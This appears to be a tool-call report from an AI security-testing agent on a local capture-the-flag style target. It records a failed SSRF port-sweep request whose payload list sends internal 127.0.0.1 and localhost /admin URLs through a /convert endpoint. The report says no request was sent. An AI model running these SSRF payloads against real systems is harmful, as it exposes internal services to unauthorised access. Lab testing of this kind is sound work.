# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mq9QLkuvl0o900CHcXQq8rpTtW
- **Identifier**: ssrf_port_sweep_packet

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: flag
max-body-size: 4096
max-requests: 10
method: GET
packet: "POST /convert HTTP/1.1\r\nHost: 127.0.0.1:32831\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {{len(body)}}\r\n\r\n{{body}}"
query: {}
redirect-times: 3
runtime_id: 478d23bb-fd36-4094-9c2c-ebde08b637e4
timeout: 10
variables:
    body:
        - url=http%3A%2F%2F127.0.0.1%3A5000%2Fadmin
        - url=http%3A%2F%2F127.0.0.1%3A8000%2Fadmin
        - url=http%3A%2F%2F127.0.0.1%3A8080%2Fadmin
        - url=http%3A%2F%2F127.0.0.1%3A80%2Fadmin
        - url=http%3A%2F%2F127.0.0.1%3A8888%2Fadmin
        - url=http%3A%2F%2F127.0.0.1%3A3000%2Fadmin
        - url=http%3A%2F%2F127.0.0.1%3A9000%2Fadmin
        - url=http%3A%2F%2F127.0.0.1%3A5001%2Fadmin
        - url=http%3A%2F%2Flocalhost%3A5000%2Fadmin
        - url=http%3A%2F%2Flocalhost%3A8080%2Fadmin
``````````

## Execution Result Preview

``````````
OBSERVATIONS:
exec yakc with code failed: Panic Stack:
__yak_main__
483 |     if fuzztag {
 484 |         packets, renderErr = fuzz.RenderHTTPTemplate(packet, variables, maxRequests, requestCtx)
 485 |         if renderErr != nil {
 486 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 487 |         }
 488 |     }
 489 |     for _, renderedPacket := range packets {

YakVM Panic: FuzzTag render failed before sending: unknown template tag "len". max-requests=10; no request was sent. Recovery: fix the malformed/unknown FuzzTag or missing variable shown above, or set fuzztag=false to send the template literally.[error] exec yakc with code failed: Panic Stack:
__yak_main__
483 |     if fuzztag {
 484 |         packets, renderErr = fuzz.RenderHTTPTemplate(packet, variables, maxRequests, requestCtx)
 485 |         if renderErr != nil {
 486 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 487 |         }
 488 |     }
 489 |     for _, renderedPacket := range packets {

YakVM Panic: FuzzTag render failed before sending: unknown template tag "len". max-requests=10; no request was sent. Recovery: fix the malformed/unknown FuzzTag or missing variable shown above, or set fuzztag=false to send the template literally.


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/34_session_20261201_478d2/task_react-http12700132831admin_interface-3Mq9HsiK/tool_calls/7_do_http_request_ssrf_port_sweep_packet/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/34_session_20261201_478d2/task_react-http12700132831admin_interface-3Mq9HsiK/tool_calls/7_do_http_request_ssrf_port_sweep_packet/result.txt
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/34_session_20261201_478d2/task_react-http12700132831admin_interface-3Mq9HsiK/tool_calls/7_do_http_request_ssrf_port_sweep_packet/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/34_session_20261201_478d2/task_react-http12700132831admin_interface-3Mq9HsiK/tool_calls/7_do_http_request_ssrf_port_sweep_packet/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/34_session_20261201_478d2/task_react-http12700132831admin_interface-3Mq9HsiK/tool_calls/7_do_http_request_ssrf_port_sweep_packet/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/34_session_20261201_478d2/task_react-http12700132831admin_interface-3Mq9HsiK/tool_calls/7_do_http_request_ssrf_port_sweep_packet/result.txt)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/34_session_20261201_478d2/task_react-http12700132831admin_interface-3Mq9HsiK/tool_calls/7_do_http_request_ssrf_port_sweep_packet/manifest.json)
